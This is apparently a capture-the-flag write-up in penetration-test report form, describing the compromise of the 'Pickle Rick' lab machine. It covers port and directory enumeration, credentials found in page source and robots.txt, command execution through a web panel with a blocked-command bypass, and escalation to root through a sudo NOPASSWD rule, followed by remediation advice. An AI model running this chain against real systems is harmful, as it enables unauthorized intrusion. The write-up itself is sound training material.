# Web Application Penetration Testing Report — Pickle Rick

**Prepared by:** Leandro Araya
**Date:** 08/19/2026

---

# 1. Scope / Target

| Item                  | Details                |
| --------------------- | ---------------------- |
| **Target**            | `10.64.188.149`        |
| **Service**           | HTTP (port 80)         |
| **Secondary service** | SSH (port 22)          |
| **Objective**         | Obtain the three flags |

---

# 2. Enumeration

## Tool: Nmap

**Command:**

```bash
nmap -p- -sV -sC 10.64.188.149
```

**Result:** Port 22 OpenSSH and port 80 HTTP. Port 80 was prioritized because an HTTP service was exposed and represented a larger attack surface for further enumeration.

---

## Tool: Gobuster

**Command:**

```bash
gobuster dir -u http://10.64.188.149/ -w /usr/share/wordlists/dirb/common.txt -x php,html,txt
```

**Result:** Access to hidden pages like `robots.txt` and `login.php`.

---

# 3. Findings and Exploitation Path

## Finding 1 — Sensitive Information Disclosure in Web Source

A username was found by inspecting the coding source:

```html
<!--
    Note to self, remember username!
    
    Username: R1ckRul3s
-->
```

**Impact:** The exposure of valid account information reduces the effort required to authenticate.

---

## Finding 2 — Sensitive Information Exposed Through `robots.txt`

By going to:

```text
http://10.64.188.149/robots.txt
```

a string was found and was used as the password for the discovered name:

```text
Wubbalubbadubdub
```

**Impact:** Exposed credentials can permit unauthorized application access.

---

## Finding 3 — Application Command Execution

The discovered credentials were used on the login page:

```text
/login.php
```

Now we have access to a **Command Panel**.

The panel permitted commands to be executed as the web server user. As shown in the screenshot, the command `ls` was used to list all the files.

![Command Panel showing the ls command being used to list files](images/figure-1.png)

Then we tried to see what was inside `Sup3rS3cretPickl3Ingred.txt`. The command `cat` was restricted.

We used `less` as an alternative:

```bash
less Sup3rS3cretPickl3Ingred.txt
```

**First flag found.**

If we see the result from the last command, we can also see a file called `clue.txt`:

```text
"Look around the file system for the other ingredient"
```

The command `ls -la /home` was used to see what was in the file system:

```bash
ls -la /home
```

**Result:**

```text
total 16
drwxr-xr-x 4 root root 4096 Feb 10 2019 .
drwxr-xr-x 23 root root 4096 Aug 19 02:47 ..
drwxrwxrwx 2 root root 4096 Feb 10 2019 rick
drwxr-xr-x 5 ubuntu ubuntu 4096 Jul 11 2024 ubuntu
```

There is a directory with the name `rick`, so we opened it with:

```bash
ls -la /home/rick
```

**Result:**

```text
total 12
drwxrwxrwx 2 root root 4096 Feb 10 2019 .
drwxr-xr-x 4 root root 4096 Feb 10 2019 ..
-rwxrwxrwx 1 root root 13 Feb 10 2019 second ingredients
```

There it is: our file `second ingredients` to get the second flag.

The problem with the space in the filename was solved by running:

```bash
less "/home/rick/second ingredients"
```

**Result:** Second flag found.

---

## Finding 4 — Excessive Sudo Privileges / Privilege Escalation

By running the command:

```bash
sudo -l
```

we'll see this:

```text
User www-data may run the following commands on ip-10-64-188-149:
    (ALL) NOPASSWD: ALL
```

The web server account was permitted to execute all commands through `sudo` without password authentication.

**Impact:** An attacker who gains command execution as `www-data` can execute commands with root privileges, resulting in full system compromise.

### Exploitation Evidence

```bash
sudo ls -la /root
```

By running this command, we found the file that contains the third flag, `3rd.txt`, which was read using `sudo`.

---

# 4. Risk and Remediation

### Primary Security Issue

The most significant weakness identified is that `www-data` can execute arbitrary commands as root using `sudo` without authentication.

### Recommended Remediation

* Remove the `(ALL) NOPASSWD: ALL` rule for the web server account.
* Apply least privilege to service accounts.
* Do not expose credentials or sensitive information through public web resources.
* Restrict or remove application functionality that permits arbitrary operating-system command execution.

---

# 5. Lessons Learned

The attack path demonstrates the importance of systematic enumeration.

The compromise didn't depend on a single named CVE; progress resulted from:

1. Information disclosure
2. Exposed credentials
3. Application command execution
4. Filesystem enumeration
5. Excessive sudo privileges

Together, these steps allowed the attacker to progress from initial web enumeration to full system compromise.
